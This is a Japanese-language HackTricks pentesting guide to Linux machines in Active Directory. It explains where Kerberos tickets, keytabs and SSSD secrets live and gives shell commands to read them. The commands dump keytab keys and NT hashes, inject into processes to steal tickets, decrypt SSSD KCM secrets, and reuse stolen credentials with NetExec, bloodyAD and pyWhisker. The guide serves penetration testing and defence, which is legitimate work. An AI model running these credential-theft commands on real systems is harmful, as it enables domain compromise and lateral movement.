# <span class="translation-source-anchor" id="linux-active-directory"></span>LinuxのActive Directory

{{#include ../../banners/hacktricks-training.md}}

LinuxマシンもActive Directory環境内に存在することがあります。

AD内のLinuxマシンは、Kerberosの認証情報をローカルに**保存**できます。ユーザーのccache、マシン／サービスのkeytab、SSSDが管理するシークレットなどです。これらのアーティファクトは通常、他のKerberos認証情報と同様に再利用できます。その大半を読み取るには、チケットの所有者であるユーザー、またはマシンの**root**である必要があります。<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="enumeration"></span>列挙

### <span class="translation-source-anchor" id="ad-enumeration-from-linux"></span>LinuxからのAD列挙

Linux上でADにアクセスできる場合（またはWindows上でbashを使える場合）、[https://github.com/lefayjey/linWinPwn](https://github.com/lefayjey/linWinPwn)を試してADを列挙できます。

LinuxからADを列挙する**その他の方法**については、次のページも参照してください。


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

### FreeIPA

FreeIPAは、主に**Unix**環境向けの、Microsoft Windows **Active Directory**のオープンソース**代替製品**です。Active Directoryに類似した管理機能を実現するため、完全な**LDAPディレクトリ**と、MIT **Kerberos**鍵配布センターを組み合わせています。Dogtagの**証明書システム**を利用してCAおよびRAの証明書管理を行い、スマートカードを含む**多要素**認証をサポートします。SSSDはUnixの認証プロセスに統合されています。<sup>[[14]](#references)[[15]](#references)</sup> 詳細はこちらを参照してください。


{{#ref}}
../software-information/freeipa-pentesting.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-joined-host-artefacts"></span>ドメイン参加済みホストのアーティファクト

チケットを扱う前に、**ホストがどのようにADに参加したか**、また**Kerberosの認証情報が実際にどこに保存されているか**を確認してください。最新のLinuxホストでは、通常`realmd` + `adcli` + `sssd`で管理されており、`/tmp`内の単なるフラットファイルではありません。<sup>[[10]](#references)</sup>

```bash
# Is the host joined to a realm/domain?
realm list 2>/dev/null
adcli testjoin 2>/dev/null

# SSSD / Kerberos configuration
grep -R "ad_domain\|krb5_realm\|cache_credentials\|ldap_id_mapping" /etc/sssd/sssd.conf /etc/sssd/conf.d 2>/dev/null
grep -R "default_ccache_name" /etc/krb5.conf /etc/krb5.conf.d 2>/dev/null

# Machine account and local Kerberos artefacts
klist -k /etc/krb5.keytab 2>/dev/null
find /var/lib/sss -maxdepth 3 \( -name '*.ldb' -o -name '.secrets.mkey' -o -name 'ccache_*' \) -ls 2>/dev/null
find /tmp /run/user -maxdepth 2 -name 'krb5cc*' -ls 2>/dev/null
```

これにより、ホストがADを信頼しているか、SSSDがIDやチケットをキャッシュしているか、また悪用可能な**マシン／サービスのkeytab**や**KCMシークレット**があるかをすばやく確認できます。<sup>[[4]](#references)[[10]](#references)</sup>

`/var/lib/sss/db/cache_*.ldb`は、Kerberosのccacheおよび`/var/lib/sss/secrets/secrets.ldb`とは別に扱ってください。ドメインで`cache_credentials = true`が設定されており、**かつ**ユーザーが以前そのホストで認証している場合、`cache_*.ldb`ファイルにはオフラインパスワード検証子が保存されていることがあります。通常、これらのファイルを読み取れるのは特権アクセスを持つユーザーだけです。キャッシュファイルや設定が有効であるだけでは、現在も利用可能なパスワードがあるとは限りません。結論を出す前に、ドメインごとの有効な設定と実際にキャッシュされているIDを確認してください。[Red HatのSSSD認証情報キャッシュに関するドキュメント](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/epub/configuring_authentication_and_authorization_in_rhel/overview-single-sign-on_introduction-to-system-authentication)を参照してください。LinuxとADの間にある別個のID境界では、サービスがチケットを受け入れ、プリンシパルを該当するUnixアカウントにマッピングする場合に限り、[異なるベンダー間のKerberos名マッピング](https://www.pentestpartners.com/security-blog/a-broken-marriage-abusing-mixed-vendor-kerberos-stacks/)が重要になります。チケットを受け入れ、そのプリンシパルを該当するUnixアカウントにマッピングします。

`ksu`があるホストでは、有効なKerberosプリンシパルが**ローカルのターゲットアカウント**（rootを含む）にアクセスできるのは、そのアカウントが当該プリンシパルを許可している場合に限られます。[MIT Kerberosのドキュメント](https://web.mit.edu/Kerberos/www/krb5-latest/doc/user/user_commands/ksu.html)では、ターゲットのホームディレクトリにある`.k5login`ファイルと`.k5users`ファイル、およびどちらも存在しない場合の名前マッピングへのフォールバックについて説明しています。`.k5users`では`ksu -e`で実行できるコマンドを制限することもできます。ファイル名だけではシェルへのアクセスが可能だとは証明できません。対象アカウント、ファイルの所有者と権限、読み取り可能な認可エントリー、利用可能なKerberos認証情報、および有効なマッピングルールを正確に確認してください。rootのホームディレクトリにアクセスできない場合、認可状態は不明のままです。受動的な列挙では、チケットを要求したり`ksu`を実行したりせずに、これらのパスと権限を一覧表示してください。

スケジュールされたバックアップが、間接的に`.k5login`の認可境界を作り出すことがあります。より高い権限を持つアカウントが、権限の低いユーザーが書き込み可能なディレクトリを自身のホームディレクトリに再帰的にコピーする場合は、コピーに隠しファイルが含まれること、コピー先のパスがそのアカウントの実効ホームディレクトリであること、さらに、作成されたファイルの所有者がKerberosログインサービスに受け入れられることを確認してください。たとえば、[rsyncのドキュメント](https://download.samba.org/pub/rsync/rsync.1.html)によると、`-a --no-owner`を指定すると、コピー先に新たに作成されたファイルの所有者は受信側ユーザーになります。[MIT Kerberosのドキュメント](https://web.mit.edu/kerberos/www/krb5-latest/doc/user/user_config/k5login.html)では、そのユーザーの`.k5login`に記載されたプリンシパルによってアクセスが許可される仕組みを説明しています。スケジュールされたジョブのRunAs ID、ソースへの書き込み権限、実効的なrsyncオプション、GSSAPIを有効にしたログイン、および記載されたプリンシパルの有効なチケットを確認してください。ソースディレクトリが書き込み可能であることや、rsyncコマンドがスケジュールされていることだけでは、この経路が成立するとは証明できません。

読み取り可能なキータブについても、プリンシパルごとの確認が必要です。管理者を示す名前のプリンシパルがキータブに含まれていても、それだけでは管理者権限があるとは証明できません。許可されるプリンシパル操作は[KDCの`kadm5.acl`ポリシー](https://web.mit.edu/Kerberos/www/krb5-1.22/doc/admin/conf_files/kadm5_acl.html)によって制御されます。キータブへのアクセスをrootへの経路と見なす前に、プリンシパル、有効なACL、ローカルの`ksu`またはログイン認可をそれぞれ確認してください。受動的なトリアージでは、キーを使ったりKDCに接続したりせずに、キータブのパスと権限を一覧表示できます。

## <span class="translation-source-anchor" id="playing-with-tickets"></span>チケットを試す

### <span class="translation-source-anchor" id="pass-the-ticket"></span>チケットを渡す

このページでは、**Linuxホスト内でKerberosチケットを見つけられる場所**を紹介します。次のページでは、これらのCCacheチケット形式をKirbi（Windowsで使用する形式）に変換する方法と、PTT攻撃の実行方法を説明します。


{{#ref}}
../../windows-hardening/active-directory-methodology/pass-the-ticket.md
{{#endref}}

**Linux固有のチケット収集ワークフロー**（`FILE`、`DIR`、`KEYRING`、`KCM`、`/proc`など）については、専用ページをご覧ください。

{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/harvesting-tickets-from-linux.md
{{#endref}}

### <span class="translation-source-anchor" id="ccache-ticket-reuse-from-tmp"></span>/tmpからのCCACHEチケット再利用

CCACHEファイルは、**Kerberos認証情報を保存する**ためのバイナリ形式です。`FILE:/tmp/krb5cc_%{uid}`は現在も一般的ですが、最近のLinux環境では`DIR:/run/user/%{uid}/krb5cc*`、`KEYRING:persistent:%{uid}`、または`KCM:%{uid}`も使用されます。チケットが`/tmp`にあると決めつける前に、環境変数 **`KRB5CCNAME`** と`default_ccache_name`の設定を確認してください。<sup>[[1]](#references)[[3]](#references)</sup>

```bash
# Where is the current process reading credentials from?
env | grep KRB5CCNAME
grep -R "default_ccache_name" /etc/krb5.conf /etc/krb5.conf.d 2>/dev/null
klist -l 2>/dev/null

# FILE / DIR caches commonly seen on joined Linux hosts
find /tmp /run/user -maxdepth 2 -name 'krb5cc*' -ls 2>/dev/null

# Prepare to reuse a FILE cache
export KRB5CCNAME=/tmp/krb5cc_1000
klist
```

### <span class="translation-source-anchor" id="ccache-ticket-reuse-from-keyring"></span>キーリングからのCCACHEチケット再利用

**プロセスのメモリに保存されたKerberosチケットは抽出できます**。特に、マシンのptrace保護が無効になっている場合は可能です（`/proc/sys/kernel/yama/ptrace_scope`）。この目的に役立つツールは[https://github.com/TarlogicSecurity/tickey](https://github.com/TarlogicSecurity/tickey)にあり、セッションにインジェクションしてチケットを`/tmp`にダンプすることで抽出を容易にします。<sup>[[1]](#references)[[16]](#references)</sup>

このツールを設定して使用するには、以下の手順に従います。

```bash
git clone https://github.com/TarlogicSecurity/tickey
cd tickey/tickey
make CONF=Release
/tmp/tickey -i
```

この手順では、さまざまなセッションへのインジェクションを試みます。抽出したチケットが`/tmp`に`__krb_UID.ccache`という命名規則で保存されると、成功したことを示します。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="ccache-ticket-reuse-from-sssd-kcm"></span>SSSD KCMからのCCACHEチケットの再利用

SSSDは、データベースのコピーを`/var/lib/sss/secrets/secrets.ldb`に保持しています。対応するキーは、`/var/lib/sss/secrets/.secrets.mkey`に隠しファイルとして保存されています。デフォルトでは、**root**権限がある場合にのみキーを読み取れます。<sup>[[4]](#references)</sup>

--databaseおよび--keyパラメーターを指定して **`SSSDKCMExtractor`** を実行すると、データベースが解析され、**シークレットが復号されます**。<sup>[[4]](#references)</sup>

```bash
git clone https://github.com/fireeye/SSSDKCMExtractor
python3 SSSDKCMExtractor.py --database secrets.ldb --key secrets.mkey
```

この抽出ツールは、生のKerberos JSONペイロードを出力します。pass-the-cache/pass-the-ticket操作の前に、使用可能なチケットキャッシュまたは別のチケット形式に変換してください。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="quick-keytab-triage"></span>keytabの簡易トリアージ

```bash
# Inspect available principals and enctypes
klist -k -e /etc/krb5.keytab

# Request a TGT directly from the keytab
kinit -k -t /etc/krb5.keytab 'host/web01.domain.local@DOMAIN.LOCAL'
klist
```

### <span class="translation-source-anchor" id="extract-accounts-from-etckrb5keytab"></span>/etc/krb5.keytabからアカウントを抽出する

root権限で動作するサービスに不可欠なサービスアカウントキーは、**`/etc/krb5.keytab`** ファイルに安全に保存されています。これらのキーはサービスのパスワードに相当するため、厳重な機密保持が必要です。<sup>[[5]](#references)</sup>

keytabファイルの内容を調べるには、**`klist`** を使用できます。Linuxでは、`klist -k -K -e`を実行すると、プリンシパル、キーのバージョン番号、暗号化タイプ、および生のキー素材が表示されます。キータイプが**23 / RC4-HMAC**の場合、そのキー値はプリンシパルの**NTハッシュ**でもあります。<sup>[[6]](#references)[[17]](#references)</sup>

```bash
klist -k -K -e /etc/krb5.keytab
# RC4-HMAC entries expose reusable NTLM material; AES entries do not
```

Linuxユーザー向けの **`KeyTabExtract`** は、NTLMハッシュの再利用に活用できるRC4 HMACハッシュを抽出する機能を備えています。ただし、keytabに**etype 23 / RC4-HMAC**の素材が残っている場合に限り有効です。**AESのみ**の環境では、再利用可能なNTハッシュを取得できない場合がありますが、Kerberos経由でkeytabを使って直接認証することは可能です。<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

```bash
python3 keytabextract.py krb5.keytab
# Expected output varies based on hash availability
```

macOSでは、**`bifrost`** がkeytabファイルの分析ツールとして機能します。<sup>[[8]](#references)</sup>

```bash
./bifrost -action dump -source keytab -path /path/to/your/file
```

抽出したアカウント情報とハッシュ情報を使い、**`NetExec`** などのツールでサーバーに接続できます。<sup>[[9]](#references)</sup>

```bash
# NTLM/RC4 material recovered from etype 23 entries
nxc smb 10.XXX.XXX.XXX -u 'ServiceAccount$' -H "HashPlaceholder" -d "YourDOMAIN"

# Or reuse a Kerberos cache directly
KRB5CCNAME=owned.ccache nxc smb <DC_FQDN> --use-kcache
```

### <span class="translation-source-anchor" id="reuse-the-machine-account-from-etckrb5keytab"></span>`/etc/krb5.keytab`からマシンアカウントを再利用する

`realmd`/`adcli`/`sssd`でドメインに参加しているシステムでは、`/etc/krb5.keytab`に通常、**コンピューターアカウント**と1つ以上の**ホスト／サービスプリンシパル**が含まれています。**root**権限がある場合、単にダンプするのではなく、`klist -k`に表示されるプリンシパルのいずれかを使ってTGTを要求し、Linuxホスト自体として操作してください。<sup>[[10]](#references)</sup>

```bash
# Identify usable principals first
klist -k /etc/krb5.keytab

# Then request a TGT with one of the listed principals
kinit -k -t /etc/krb5.keytab 'host/web01.domain.local@DOMAIN.LOCAL'
klist

# Validate LDAP / service access using that machine identity
ldapwhoami -Y GSSAPI -H ldap://dc.domain.local
kvno ldap/dc.domain.local
```

これは、**コンピューターオブジェクト**自体がADで委任された権限を持つ場合や、ホストが**gMSA**などの他のシークレットを取得できる場合に特に役立ちます。<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="reuse-stolen-kerberos-material-with-linux-first-ad-tooling"></span>Linuxを主軸とするADツールを使って、窃取したKerberos認証情報を再利用する

有効な`ccache`または使用可能なkeytabがあれば、すべてを先にWindows形式へ変換することなく、**Linuxから直接** ADに対して操作できます。最新のツールの多くは、`KRB5CCNAME` / Kerberos認証をネイティブにサポートしています。<sup>[[9]](#references)[[11]](#references)[[12]](#references)</sup>

```bash
# Reuse a stolen cache with bloodyAD for LDAP-side actions
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local get object 'CN=Domain Admins,CN=Users,DC=corp,DC=local'

# Reuse the same cache with pyWhisker when you already have write access
KRB5CCNAME=owned.ccache python3 pywhisker.py -d corp.local -k --dc-ip dc.corp.local \
  --target 'WEB01$' --action list
```

これは**Linuxでの侵害後の活動**と**ADオブジェクトの悪用**をつなぐよい方法です。オブジェクトレベルでの具体的な悪用手法については、こちらを参照してください：

{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

{{#ref}}
../../windows-hardening/active-directory-methodology/acl-persistence-abuse/shadow-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="linux-gmsa--managed-service-account-artefacts"></span>LinuxのgMSA / Managed Service Accountのアーティファクト

最近のLinux環境では、ADから**Managed Service Account**を直接利用できます。実際には、Linuxサーバーを侵害した後、ホストのkeytabだけでなく、gMSAから生成された**サービス固有のkeytab**も見つかる可能性があります。確認すべき一般的な場所は、`/etc/gmsad.conf`、デプロイ環境固有の設定ファイル、および`/etc`以下の追加の`*.keytab`ファイルです。<sup>[[2]](#references)[[13]](#references)</sup>

```bash
# Look for gMSA-related configuration and extra keytabs
grep -R "gMSA_\|principal =\|keytab =" /etc/gmsad.conf /etc/gmsad.d 2>/dev/null
find /etc -maxdepth 2 -name '*.keytab' -ls 2>/dev/null

# Inspect the host keytab and any service keytab you find
klist -kt /etc/krb5.keytab
klist -kt /etc/service.keytab

# If a service/gMSA keytab exists, request a TGT with it
kinit -kt /etc/service.keytab 'svc_web$@DOMAIN.LOCAL'
klist
```

これにより、**Windowsのエンドポイントに一切触れずに**、そのgMSAに関連付けられたSPNに対して再利用可能なKerberos IDを取得できます。<sup>[[13]](#references)</sup>ADでより高い権限を得た後に行う**ドメイン側**のgMSA/dMSAの悪用については、こちらを参照してください：

{{#ref}}
../../windows-hardening/active-directory-methodology/golden-dmsa-gmsa.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Kerberos（II）：Kerberosを攻撃する方法](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [管理サービスアカウントを使用したADへのアクセス – RHELシステムとActive Directoryの直接統合](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/integrating_rhel_systems_directly_with_windows_active_directory/assembly_accessing-ad-with-a-managed-service-account_integrating-rhel-systems-directly-with-active-directory)
- [3] [Kerberos環境変数 – MIT Kerberosドキュメント](https://web.mit.edu/Kerberos/krb5-latest/doc/user/user_config/kerberos.html)
- [4] [SSSDKCMExtractor](https://github.com/mandiant/SSSDKCMExtractor)
- [5] [keytab – MIT Kerberosドキュメント](https://web.mit.edu/kerberos/krb5-latest/doc/basic/keytab_def.html)
- [6] [RFC 4757：Microsoft Windowsで使用されるRC4-HMAC Kerberos暗号化方式](https://www.rfc-editor.org/rfc/rfc4757)
- [7] [KeyTabExtract](https://github.com/sosdave/KeyTabExtract)
- [8] [bifrost](https://github.com/its-a-feature/bifrost)
- [9] [Kerberosの使用 | NetExec](https://www.netexec.wiki/getting-started/using-kerberos)
- [10] [アイデンティティドメインの検出と参加 | Red Hat Enterprise Linux](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/windows_integration_guide/realmd-domain)
- [11] [bloodyADユーザーガイド](https://github.com/CravateRouge/bloodyAD/wiki/User-Guide)
- [12] [pyWhisker](https://github.com/ShutdownRepo/pywhisker)
- [13] [gmsad](https://github.com/cea-sec/gmsad)
- [14] [概要 | FreeIPAドキュメント](https://www.freeipa.org/About.html)
- [15] [FreeIPA 4.11.0リリースノート](https://www.freeipa.org/release-notes/4-11-0.html)
- [16] [Yama – Linuxカーネルドキュメント](https://docs.kernel.org/admin-guide/LSM/Yama.html)
- [17] [klist – MIT Kerberosドキュメント](https://web.mit.edu/kerberos/krb5-current/doc/user/user_commands/klist.html)

{{#include ../../banners/hacktricks-training.md}}
